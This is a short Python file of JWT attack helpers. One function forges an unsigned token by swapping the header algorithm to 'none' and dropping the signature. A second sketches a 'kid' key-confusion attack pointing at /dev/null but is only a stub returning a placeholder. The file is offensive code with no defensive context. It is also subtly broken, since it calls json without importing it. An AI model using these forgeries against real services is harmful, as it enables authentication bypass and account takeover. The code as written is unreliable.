# /*
# * Copyright © Devin B. Royal. All Rights Reserved. | Status: Active Engineering
# */

import jwt # PyJWT
import base64

def forge_none_alg(token):
    header = {"alg": "none", "typ": "JWT"}
    payload = jwt.decode(token, options={"verify_signature": False})
    h_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().replace("=", "")
    p_b64 = base64.urlsafe_b64encode(json.dumps(payload).encode()).decode().replace("=", "")
    return f"{h_b64}.{p_b64}."

def kid_confusion(token, path="/dev/null"):
    header = {"alg": "RS256", "typ": "JWT", "kid": path}
    # ... logic for forcing symmetric verification ...
    return "FORGED_TOKEN_STUB"

# Full implementation integrates with main auth.sh

# /*
# * End Copyright © Devin B. Royal. All Rights Reserved.
# */
